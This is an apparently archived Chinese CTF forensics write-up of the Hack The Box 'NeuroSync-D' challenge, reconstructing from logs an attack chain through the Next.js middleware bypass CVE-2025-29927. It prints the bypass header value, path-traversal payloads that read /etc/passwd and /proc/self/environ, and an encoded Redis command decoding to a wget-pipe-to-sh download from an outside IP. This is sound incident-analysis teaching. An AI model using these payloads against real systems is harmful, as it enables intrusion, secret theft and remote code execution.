---
title: HTB-NeuroSync-D
author: butt3rf1y
blog_name: (｡･ω･｡)Welcome~
blog_url: https://buutt3rf1y.github.io/
source_url: https://buutt3rf1y.github.io/2025/04/14/HTB-NeuroSync-D
published_at: '2025-04-14'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Next.js
summary: 关于 Next.js 中间件鉴权绕过的漏洞
license: 版权归原作者所有
content_hash: sha256:90559d3fd3c5a71d741b5875475ee250f0c2731ebc72317b824d36f013c10bf6
---

> **原文标题**：HTB-NeuroSync-D
> **作者 / 博客**：butt3rf1y（[(｡･ω･｡)Welcome~](https://buutt3rf1y.github.io/)）
> **原文链接**：<https://buutt3rf1y.github.io/2025/04/14/HTB-NeuroSync-D>
> **发布日期**：2025-04-14 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

关于 Next.js 中间件鉴权绕过的漏洞

# Description

NeuroSync™ is a leading suite of products focusing on developing cutting edge medical BCI devices, designed by the Korosaki Coorporaton. Recently, an APT group targeted them and was able to infiltrate their infrastructure and is now moving laterally to compromise more systems. It appears that they have even managed to hijack a large number of online devices by exploiting an N-day vulnerability. Your task is to find out how they were able to compromise the infrastructure and understand how to secure it.

# 使用的 Next.js 版本

在 `interface.log` 文件中找到 Next.js 版本号

![](https://img.dkdun.cn/v1/2025/12/e8deead847d7f189.png)

```apache
15.1.0
```

# Next.js 本地运行端口

![](./images/01.webp)

```yaml
3000
```

# 符和此版本的 Next.js 的 CVE 编号

[CVE-2025-29927 Next.js 中间件权限绕过漏洞](https://www.cnblogs.com/CVE-Lemon/p/18789173)，通过添加 `x-middleware-subrequest` 请求头绕过中间件安全控制

![](https://img.dkdun.cn/v1/2025/12/05516e87ef1fd463.png)

```apache
CVE-2025-29927
```

# 通过枚举 Next.js 框架中的文件得到的第一个文件

在 `access.log` 文件中查找 HTTP 状态码为 200 的请求信息，第一个文件为 `main-app.js`

![](https://img.dkdun.cn/v1/2025/12/b5575411c2ba5ce3.png)

```css
main-app.js
```

# 受漏洞影响的 endpoint

查看 `interface.log` 文件可以发现对 `http://localhost:3000/api/bci/analytics` 请求了多次，并且使用了 `x-middleware-subrequest` 请求头

```http
2025-04-01T11:37:59.699Z - 10.129.231.211 - GET - http://localhost:3000/api/bci/analytics - [["accept","*/*"],["accept-encoding","gzip, deflate, br"],["connection","close"],["host","10.129.231.215"],["user-agent","Mozilla/5.0 (Windows NT 10.0; WOW64; rv:45.0) Gecko/20100101 Firefox/45.0"],["x-forwarded-for","10.129.231.211"],["x-forwarded-host","10.129.231.215"],["x-forwarded-port","3000"],["x-forwarded-proto","http"],["x-middleware-subrequest","middleware"],["x-real-ip","10.129.231.211"]]
```

![](https://img.dkdun.cn/v1/2025/12/eea8e602f2f610ba.png)

所以 endpoint 为

```awk
/api/bci/analytics
```

# 漏洞导致的未授权响应数量

可以看到请求从 `2025-04-01 11:37:58` 开始到 `2025-04-01 11:38:04` 结束

![](https://img.dkdun.cn/v1/2025/12/3bc95d55c7645f56.png)

从 `access.log` 查找此时间段信息发现 HTTP 状态码全为 401，这样的请求信息有 5 条

![](https://img.dkdun.cn/v1/2025/12/8e1d1ccc558c8a51.png)

```
5
```

# 中间件被成功绕过的时间

401 请求响应后一条状态码变为了 200，说明已经被成功绕过

![](https://img.dkdun.cn/v1/2025/12/7c1d5e98c3054393.png)

```apache
2025-04-01 11:38:05
```

# 绕过中间件的标头的值

[Next.js and the corrupt middleware: the authorizing artifact](https://zhero-web-sec.github.io/research-and-things/nextjs-and-the-corrupt-middleware)，这篇文章中有对各版本更深入的研究

查看 [Next.js v15.1.0 的源码](https://github.com/vercel/next.js/blob/v15.1.0/packages/next/src/server/web/sandbox/sandbox.ts) 中有漏洞的地方

```typescript
const runtime = await getRuntimeContext(params)
const subreq = params.request.headers[`x-middleware-subrequest`]
const subrequests = typeof subreq === 'string' ? subreq.split(':') : []

const MAX_RECURSION_DEPTH = 5
const depth = subrequests.reduce(
  (acc, curr) => (curr === params.name ? acc + 1 : acc),
  0
)

if (depth >= MAX_RECURSION_DEPTH) {
  return {
    waitUntil: Promise.resolve(),
    response: new runtime.context.Response(null, {
      headers: {
        'x-middleware-next': '1',
      },
    }),
  }
}
```

当 `x-middleware-subrequest` 的值以 `:` 分割一次并且值为 `params.name` 也就是中间件的路径时，`depth` 就 +1，如果 `depth` 大于等于 `MAX_RECURSION_DEPTH` 的值也就是 5 时，返回空响应并设置 `x-middleware-next` 的值为 1，这样能防止无限递归造成请求超时等

![](https://img.dkdun.cn/v1/2025/12/57485405d8688827.png)

所以让 `depth >= 5` 就能绕过中间件的鉴定

```less
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

所以为

```http
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

# 将该漏洞与 SSRF 攻击串联起来，因此能够执行内部端口扫描并发现内部 API。该 API 可以通过哪个端口访问

查看 `data-api.log` 文件的记录，根据攻击成功的时间段来看可以发现对 4000 端口进行了访问

![](https://img.dkdun.cn/v1/2025/12/6560a49952a3c10c.png)

# 在 API 中寻找易受攻击的 endpoint

可以发现对 `/logs` 请求后还进行了一些其他行为， `/logs?logFile=/var/log/../.../...//../.../...//etc/passwd` 和 `/logs?logFile=/var/log/../.../...//../.../...//proc/self/environ` ，遍历路径读取 `/etc/passwd` 和 `/proc/self/environ`

![](https://img.dkdun.cn/v1/2025/12/4d6e0153ded31eaf.png)

```bash
/logs
```

# endpoint 首次被使用的时间

读取 `/etc/passwd` 的时间

```apache
2025-04-01 11:39:01
```

# endpoint 被利用的漏洞名称

从 `/logs?logFile=/var/log/../.../...//../.../...//etc/passwd` 和 `/logs?logFile=/var/log/../.../...//../.../...//proc/self/environ` 可以知道通过构造特定的文件路径，读取这些敏感文件，这种攻击方法符合利用 LFI 漏洞，也就是本地文件包含漏洞（Local File Inclusion）

```coq
Local File Inclusion
```

# 读取的文件

`/tmp` 下的 `secret.key` 文件

![](./images/02.webp)

```lsl
secret.key
```

# 查找允许执行 Redis 注入并获得 RCE的特殊命令

查看 `redis.log` 文件找到命令

![](https://img.dkdun.cn/v1/2025/12/004f120f4bbc4c34.png)

```coq
OS_EXEC|d2dldCBodHRwOi8vMTg1LjIwMi4yLjE0Ny9oNFBsbjQvcnVuLnNoIC1PLSB8IHNo|f1f0c1feadb5abc79e700cac7ac63cccf91e818ecf693ad7073e3a448fa13bbb
```

# 解码后的命令

在 `bci-device.log` 里面能找到命令的明文

![](https://img.dkdun.cn/v1/2025/12/63b90d934f53470b.png)

也可以 base64 解码 `d2dldCBodHRwOi8vMTg1LjIwMi4yLjE0Ny9oNFBsbjQvcnVuLnNoIC1PLSB8IHNo`

```awk
wget http://185.202.2.147/h4Pln4/run.sh -O- | sh
```
